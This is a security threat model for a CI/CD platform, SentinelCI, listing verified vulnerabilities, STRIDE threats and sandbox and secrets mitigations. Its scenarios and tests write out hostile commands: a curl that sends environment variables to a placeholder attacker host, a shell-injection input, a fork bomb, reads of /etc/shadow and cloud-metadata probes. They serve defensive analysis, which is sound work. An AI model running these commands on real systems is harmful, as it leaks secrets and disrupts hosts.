# SentinelCI — Security Threat Model

**Document Version:** 1.0  
**Last Audited Against Code:** 2026-12-24 (`codex/localstack-dashboard-proof`, commit `c49789a`)  
**Methodology:** Asset-Centric + Trust Boundary + STRIDE + CI/CD Execution Threat Analysis  
**Compliance Disclaimer:** SentinelCI has **not** undergone penetration testing or security compliance certification (SOC 2, ISO 27001, SLSA). No compliance is claimed.

---

## 1. System Assets (What Must Be Protected)

| Asset ID | Asset | Description | Impact if Compromised |
|---|---|---|---|
| **A-01** | **Customer Source Code & Intellectual Property** | Private repositories cloned during builds, diffs, and build workspaces | Severe confidentiality breach, IP theft, legal liability |
| **A-02** | **Secrets, Tokens & Signing Keys** | GitHub App private keys, installation tokens, project/environment CI secrets, KMS keys, Discord/Slack webhook URLs, cloud IAM credentials | Account takeover, unauthorized production deploys, supply-chain compromise |
| **A-03** | **Security Gate Decisions & Evidence Integrity** | Normalized `sentinelci-result.json`, vulnerability counts, security scores, waiver approvals, release gate verdicts | Bypassed security gates allowing critical CVEs or backdoors into production |
| **A-04** | **Build Runners & Host Infrastructure** | Worker nodes, container runtime/hypervisor, control-plane API servers, cloud metadata service | Host takeover, cross-tenant pivot, cryptomining, total platform compromise |
| **A-05** | **Build Artifacts, Container Images & SBOMs** | S3-stored reports, compiled binaries, Docker images, CycloneDX SBOMs, provenance attestations | Artifact tampering / poisoned releases shipped to downstream users |
| **A-06** | **Database & Tenant Metadata** | PostgreSQL records (users, orgs, projects, findings, waivers, audit logs) | Cross-tenant data exposure, unauthorized privilege modification, audit tampering |
| **A-07** | **Control Plane Availability & Quotas** | FastAPI API, job queue, worker capacity, S3/SQS storage, external API rate limits | Platform denial of service, runaway cloud billing |

---

## 2. Trust Boundaries

```mermaid
flowchart LR
    subgraph TB0["TB-0: Untrusted Public Internet"]
        USER["Browser / API Client"]
        FORK["Untrusted Fork PR /<br/>Malicious Repo Commit"]
        GHWH["GitHub Webhook Sender"]
    end

    subgraph TB1["TB-1: Edge / Ingress (TLS + Rate Limit + AuthN)"]
        PROXY["Reverse Proxy / Ingress<br/>(Currently: HTTP Nginx :8080)"]
        WHGW["Webhook Signature Verifier<br/>(Target)"]
    end

    subgraph TB2["TB-2: Control Plane (Trusted Application Tier)"]
        API["FastAPI Control Plane<br/>(app/main.py)"]
        AUTH["AuthN / RBAC + Tenant Isolation<br/>(Target)"]
        GATE["Fail-Closed Policy Gate & Normalizer<br/>(Target: shared sentinelci_core)"]
        VAULT["KMS Secrets Broker<br/>(Target)"]
    end

    subgraph TB3["TB-3: Data Plane (Private Subnet Only)"]
        DB[("PostgreSQL<br/>(Target)")]
        OBJ[("S3 / LocalStack<br/>Encrypted Artifacts")]
        Q[("Job Queue / SQS")]
    end

    subgraph TB4["TB-4: Untrusted Code Execution Sandbox (Zero-Trust Isolated)"]
        WORKER["Worker Host Agent<br/>(Pull-Only mTLS)"]
        SBX["Ephemeral MicroVM / gVisor Sandbox<br/>(User Repo Code + Scanners)<br/>No Docker Socket, Egress Proxy Only"]
    end

    USER -->|"HTTPS"| PROXY --> AUTH --> API
    GHWH -->|"HTTPS + HMAC-SHA256"| WHGW --> Q
    API --> GATE
    API --> DB
    API --> OBJ
    API --> VAULT
    WORKER -->|"mTLS Pull Job"| API
    FORK -->|"Cloned Inside Sandbox Only"| SBX
    WORKER -->|"Spawns Isolated"| SBX
    SBX -->|"Untrusted Raw Outputs Only"| WORKER
```

### Critical Architectural Rule on Trust Boundaries
- **TB-4 (Execution Sandbox) is ALWAYS UNTRUSTED.** User code running inside a pipeline step must be assumed malicious. Therefore, the **Control Plane (TB-2)**—never the user's build step—must run policy gate evaluation, verify scanner integrity, enforce secret scoping, and sign final release decisions.

---

## 3. Threat Actors

| Actor | Capability & Access | Primary Objectives |
|---|---|---|
| **T-1: External Unauthenticated Attacker** | Network access to public dashboard / API endpoints | Exploit missing AuthN, upload oversized/malicious payloads, exhaust S3/RAM, trigger spam notifications |
| **T-2: Malicious Contributor / Fork PR Author** | Can submit PRs or trigger workflow inputs on a repository | Poisoned Pipeline Execution (PPE), exfiltrate CI secrets, bypass security gate via crafted reports or workflow inputs |
| **T-3: Malicious Platform Tenant (Multi-Tenant)** | Authenticated user with legitimate account on Project A | Escape sandbox to read Project B's source/secrets, poison shared build caches, exploit IDOR to read other tenants' artifacts |
| **T-4: Compromised Upstream Supply Chain** | Controls a third-party GitHub Action, base Docker image, or PyPI package | Inject malware during CI build, steal OIDC/registry tokens, backdoor built images |
| **T-5: Compromised / Misconfigured Operator** | Has repo write or infra access | Accidentally commit secrets/binaries, deploy insecure config (`test` creds), disable gates without audit trail |

---

## 4. Attack Surfaces & Verified Current Vulnerabilities

### 4.1 Verified Exploitable Weaknesses in Current Codebase (Observed Today)

| ID | Vulnerability | Location | CWE | Severity | Verified Evidence |
|---|---|---|---|---|---|
| **V-01** | **GitHub Actions Expression / Script Injection** | `.github/workflows/ci.yml:45-47` | CWE-78 | **Critical** | `IMAGE_TAG_INPUT="${{ github.event.inputs.image_tag }}"` is expanded directly into bash prior to execution; a crafted input containing `"; <cmd>; #` executes arbitrary shell commands on the runner. |
| **V-02** | **Jenkins Shell / Batch Command Injection** | `Jenkinsfile:151-199` | CWE-78 | **Critical** | `params.IMAGE_TAG` is interpolated into `sh`/`bat` docker build and Trivy commands without allowlist validation. |
| **V-03** | **Fail-Open Security Gate Bypass** | `scripts/build_pipeline_result.py:117-130`, `.github/workflows/ci.yml:177-249` | CWE-636 | **Critical** | Verified via execution: when `TEST_STATUS=failure`, `LINT_STATUS=failure`, and scan files are absent, `build_result()` outputs `status="passed"`, `score=100`, `gate.passed=True`, and Stage 20 exits `0`. |
| **V-04** | **Artifact Analyzer Substring False-PASS Bypass** | `app/artifact_analysis.py:86-94` | CWE-20 | **High** | Verified via execution: uploading `"Please follow the workflow below"` matches `re.search("low", ...)` inside `"follow"`/`"workflow"`/`"below"` and returns `PASS (100)` instead of `REVIEW (N/A)`. `"Critical: -5"` also returns `PASS (100)`. |
| **V-05** | **Complete Absence of Authentication & Authorization** | `app/main.py:56-119` | CWE-306 | **Critical** | All endpoints (`/api/artifacts/upload`, `/api/artifacts`, `/api/notifications`, `/api/aws/status`, `/users/{id}`) are open to any network caller with zero authentication. |
| **V-06** | **Wildcard CORS Policy** | `app/main.py:34-39` | CWE-942 | **High** | `allow_origins=["*"]`, `allow_methods=["*"]`, `allow_headers=["*"]` allows any malicious website to submit cross-origin requests to a developer's local or deployed SentinelCI API. |
| **V-07** | **Unbounded File Upload Memory Exhaustion (DoS)** | `app/aws_service.py:77`, `app/main.py:80` | CWE-770 | **High** | `content = file_object.read()` loads the entire uploaded stream into RAM with no size limit in FastAPI (relying solely on Nginx's implicit 1 MB default if behind proxy; unprotected on port 8000 exposed by Ansible). |
| **V-08** | **Hardcoded Credential Fallbacks** | `app/aws_service.py:44-45`, `docker-compose.demo.yml:36-37` | CWE-798 | **High** | Silently falls back to `AWS_ACCESS_KEY_ID="test"` and `AWS_SECRET_ACCESS_KEY="test"` and `http://localhost:4566`. |
| **V-09** | **Mutable Supply-Chain References & Unverified Binary** | `.github/workflows/ci.yml`, `Dockerfile`, `scripts/install-tools.ps1`, `tools/jenkins/jenkins.war` | CWE-829 | **High** | Unpinned GHA action tags (`@v6`), unpinned Docker digests (`python:3.11-slim`), unpinned pip ranges (`>=`), unverified `jenkins.war` HTTP download without SHA-256 check, 95.49 MB WAR committed in Git. |
| **V-10** | **HTTP-Only Reverse Proxy & Missing Security Headers** | `deploy/nginx/default.conf`, `app/main.py`, `app/dashboard/vercel.json` | CWE-319 / CWE-693 | **High** | Nginx listens on plaintext port 80 with no TLS, HSTS, CSP, `X-Frame-Options`, or rate limiting; `vercel.json` lacks CSP and `X-Frame-Options`. |
| **V-11** | **Internal Error & Infrastructure Info Disclosure** | `app/main.py:73-93`, `app/aws_service.py:56-63` | CWE-209 | **Medium** | `/api/aws/status` and `503` responses return raw botocore exception strings and internal endpoint URLs/ARNs to callers. |
| **V-12** | **OS-Level CVEs Blind Spot in CI Container Scan** | `.github/workflows/ci.yml:138,150,162` | CWE-1104 | **High** | `vuln-type: library` instructs Trivy to skip all Debian OS package vulnerabilities in `python:3.11-slim` while `ignore-unfixed: true` hides unpatched critical CVEs entirely. |
| **V-13** | **Local Host Execution Without Sandboxing** | `scripts/run-jenkins.ps1` | CWE-265 | **High** | Running local Jenkins executes repository build steps directly on the host Windows OS with the operator's full filesystem and network privileges. |

---

## 5. STRIDE Threat Analysis

| Category | Threat Scenario | Affected Component | Current Risk | Mitigation Strategy | Mapped Roadmap IDs |
|---|---|---|---|---|---|
| **Spoofing** | Attacker sends forged GitHub webhook payload to trigger malicious build or falsify commit status | Future `/api/webhooks/github` | **Critical** | Verify `X-Hub-Signature-256` with `hmac.compare_digest` over raw body; reject invalid/missing signature (`401`); deduplicate `X-GitHub-Delivery`. | `OBJ-013` |
| **Spoofing** | Unauthorized caller accesses API endpoints or impersonates another user/worker | `app/main.py` (all routes) | **Critical** | Enforce OIDC/JWT user auth, hashed scoped API keys, and worker mTLS / short-lived job tokens; delete `/users/{id}` stub. | `OBJ-006`, `OBJ-018`, `OBJ-021` |
| **Tampering** | Malicious contributor alters scanner output or uploads crafted text report (`"follow below"`) to obtain `PASS (100)` | `app/artifact_analysis.py`, `scripts/build_pipeline_result.py` | **Critical** | Fix word-boundary regexes; fail-closed on missing/malformed scanner files; run scanners in control-plane-managed read-only stages outside untrusted user step write paths; verify SHA-256 checksums. | `OBJ-002`, `OBJ-003`, `OBJ-015`, `OBJ-017` |
| **Tampering** | Attacker injects shell commands via `image_tag` in GHA/Jenkins to tamper with build or exfiltrate secrets | `.github/workflows/ci.yml`, `Jenkinsfile` | **Critical** | Pass all workflow inputs via `env:`; enforce strict regex validation before use; SHA-pin all third-party actions. | `OBJ-004`, `OBJ-017` |
| **Repudiation** | Admin or developer waives a critical CVE, alters a policy, or deploys an artifact with no record of who did it | Entire platform (no audit log) | **High** | Implement append-only `audit_logs` table recording actor, IP, action, resource ID, before/after state, and timestamp for every security-relevant event. | `OBJ-005`, `OBJ-016`, `OBJ-022` |
| **Information Disclosure** | Cross-tenant artifact/notification/finding exposure via unauthenticated global S3/SQS endpoints | `app/main.py`, `app/aws_service.py` | **Critical** | Enforce strict tenant/project RBAC + DB row scoping; per-project S3 prefixes + short-lived presigned URLs; sanitize external error responses. | `OBJ-007`, `OBJ-022`, `OBJ-024` |
| **Information Disclosure** | Build script prints environment variables or stack traces containing secrets into CI logs | Worker log stream, `scripts/discord_notify.py` | **Critical** | Streaming worker log scrubber redacting raw, base64, and URL-encoded secret values; never inject production secrets into untrusted fork PR runs. | `OBJ-013`, `OBJ-014`, `OBJ-023` |
| **Denial of Service** | Unauthenticated attacker floods `/api/artifacts/upload` with multi-GB payloads or triggers fork bomb / infinite loop in a build job | `app/main.py`, `app/aws_service.py`, future workers | **High** | Enforce Nginx + FastAPI size limits (streaming reads), per-IP/tenant rate limits, SQS message deletion + DLQ, per-job CPU/RAM/PID/disk/wall-clock cgroup caps. | `OBJ-007`, `OBJ-019`, `OBJ-024`, `OBJ-031` |
| **Elevation of Privilege** | Malicious build script breaks out of container via Docker socket mount, root UID, or SSRF to cloud metadata (`169.254.169.254`) | Execution plane / workers | **Critical** | Ephemeral Firecracker/Kata/gVisor sandbox per job; zero Docker socket mount; rootless Kaniko/BuildKit; `--cap-drop=ALL`, `no-new-privileges`, seccomp; egress firewall blocking RFC1918 & `169.254.169.254`. | `OBJ-018`, `OBJ-019`, `OBJ-024` |

---

## 6. Deep-Dive Threat Scenarios & Mitigations

### 6.1 Pipeline Execution Threats (Poisoned Pipeline Execution & Fork PRs)
- **Scenario:** An external contributor opens a Pull Request from a fork modifying `.sentinelci.yml`, `pytest` fixtures, or `setup.py` so that executing tests runs `curl https://attacker.tld -d "$(env)"`.
- **Mitigations:**
  1. **Zero secrets for untrusted fork PRs:** Never inject repository or environment secrets into fork PR builds unless explicitly approved by a maintainer (and run with read-only GitHub token).
  2. **Immutable security stages:** Security scanning stages (SAST, SCA, secrets, container scan, gate evaluation) must be orchestrated by the SentinelCI control plane using trusted scanner images—never overridable by untrusted repo scripts.
  3. **Input sanitization:** Strictly validate branch names, tags, commit messages, and dispatch parameters; never interpolate them directly into shell scripts.

### 6.2 Container Isolation Threats
- **Scenario:** A user build attempts container escape via kernel syscall abuse, mounted `/var/run/docker.sock`, privileged capabilities (`CAP_SYS_ADMIN`), or probing host network / cloud IMDS (`169.254.169.254`).
- **Mitigations:**
  1. **Hardware/syscall-level isolation:** Execute every job inside a fresh ephemeral microVM (Firecracker / Kata Containers) or gVisor (`runsc`) sandbox; destroy the sandbox immediately after job completion.
  2. **Hardened container security context:** Non-root UID (`>=10000`), `allowPrivilegeEscalation: false`, `capabilities.drop: ["ALL"]`, `readOnlyRootFilesystem: true` (with bounded tmpfs `/tmp` and workspace volume), custom seccomp profile.
  3. **Rootless image building:** Replace Docker daemon socket mounts with rootless BuildKit or Kaniko inside the isolated sandbox.
  4. **Strict network egress control:** Route job egress through an explicit egress proxy/firewall that blocks link-local (`169.254.0.0/16`), loopback, RFC1918 control-plane/DB subnets, and internal Kubernetes API IPs.

### 6.3 Secrets Management Threats
- **Scenario:** Plaintext secrets in database backups, accidental secret echo in build logs, leaked Discord webhook URLs, or SSRF via user-supplied webhook endpoints (`scripts/discord_notify.py`).
- **Mitigations:**
  1. **Envelope encryption at rest:** Encrypt every secret with a unique Data Encryption Key (DEK) wrapped by cloud KMS / Vault (`AES-256-GCM`); never return plaintext secret values via API after creation (write-only).
  2. **Just-in-time scoped injection:** Control plane delivers only the secrets explicitly bound to `(project_id, environment_id)` to the authenticated worker over mTLS immediately prior to step execution, in memory only (never written to persistent disk).
  3. **Multi-encoding log redaction:** Worker scrubs every injected secret (verbatim, base64, URL-encoded, JSON-escaped) before streaming log chunks to the control plane or S3.
  4. **Outbound webhook SSRF protection:** Validate user-configured webhook URLs (HTTPS-only, resolve DNS and reject private/loopback/link-local IP ranges before connecting, disable redirects or revalidate post-redirect).

### 6.4 Multi-Tenant Isolation Threats
- **Scenario:** Tenant A reads Tenant B's build logs, artifacts, or vulnerabilities via sequential ID guessing (IDOR), or poisons a shared `pip`/Docker build cache to backdoor Tenant B's builds.
- **Mitigations:**
  1. **UUIDv4 / ULID resource identifiers + mandatory RBAC checks:** Every query scopes by `organization_id` derived from the authenticated principal; enforce PostgreSQL Row-Level Security (RLS) as defense-in-depth.
  2. **Zero cross-tenant cache or runner reuse:** Partition build caches by `(organization_id, project_id, branch_trust_level)`; never reuse a dirty container/VM filesystem across jobs.
  3. **Scoped object storage access:** Store artifacts under `s3://<bucket>/orgs/<org_id>/projects/<project_id>/runs/<run_id>/...` and issue short-lived (e.g., 60s) presigned URLs only after RBAC verification.

---

## 7. Residual Risks (Even After Full Mitigation)
1. **Zero-Day Hypervisor / Kernel Vulnerabilities:** Even with gVisor/Firecracker, novel kernel or hypervisor escapes remain a theoretical risk—mitigated by rapid automated host patching, short sandbox lifetimes, and strict egress segmentation.
2. **Scanner False Negatives (Zero-Day CVEs / Obfuscated Secrets):** Deterministic scanners (Trivy, Semgrep, Gitleaks) cannot detect unknown zero-days or custom-obfuscated payloads—mitigated via defense-in-depth (runtime isolation + least privilege + continuous rescanning of deployed SBOMs).
3. **Compromised Maintainer Account:** If a customer's GitHub or SentinelCI admin account is compromised, an attacker could approve waivers or merge malicious code—mitigated by mandatory MFA, four-eyes approval for waivers/production deploys, and immutable audit logs.
4. **Upstream Registry / PyPI Compromise:** Hash-locking prevents silent tampering after lock time, but a newly added compromised dependency can still enter—mitigated by lockfile diff review, SCA, and provenance checks.

---

## 8. Security Validation Requirements (Pre-Launch Gate)

Before SentinelCI accepts external users or untrusted code, **every item below must be executed and passed with documented evidence**:

1. **Automated Security Regression Suite (CI-enforced):**
   - Negative tests proving `build_pipeline_result` fails closed on missing scans, invalid JSON, failed lint, or failed tests.
   - Adversarial text/JSON input tests proving `artifact_analysis` rejects `"follow"`, `"below"`, negative numbers, malformed JSON, and disguised binaries (`REVIEW`, never `PASS`).
   - Injection tests verifying workflow inputs containing shell metacharacters (`;`, `$(...)`, `` ` ``, `|`) are rejected or safely quoted.
2. **Authorization & Multi-Tenant Penetration Tests:**
   - Automated IDOR test suite attempting cross-org/cross-project read, write, upload, trigger, waiver, and secret access across all endpoints -> `100% HTTP 403/404`.
   - Webhook forgery & replay test suite -> invalid HMAC rejected (`401`), replayed delivery ID idempotently ignored (`200`).
3. **Sandbox Escape & Egress Isolation Validation:**
   - Execute an adversarial test job attempting: reading `/etc/shadow`, mounting host paths, accessing `/var/run/docker.sock`, `curl http://169.254.169.254/latest/meta-data/`, probing control-plane DB port `5432`, running a fork bomb (`:(){ :|:& };:`), and allocating 2x memory quota -> all blocked/terminated cleanly without impacting sibling jobs.
4. **Secrets Exposure & SSRF Validation:**
   - Test job echoing secrets in plaintext, `base64`, and URL-encoded forms -> zero secret bytes appear in stored logs, UI, or Discord alerts.
   - Outbound webhook test targeting `http://127.0.0.1:8000` and `http://169.254.169.254` -> rejected before socket connect.
5. **External / Independent Security Review:**
   - Full OWASP ASVS Level 2 check + third-party or independent red-team penetration test covering API, AuthN/AuthZ, and worker sandbox before General Availability.
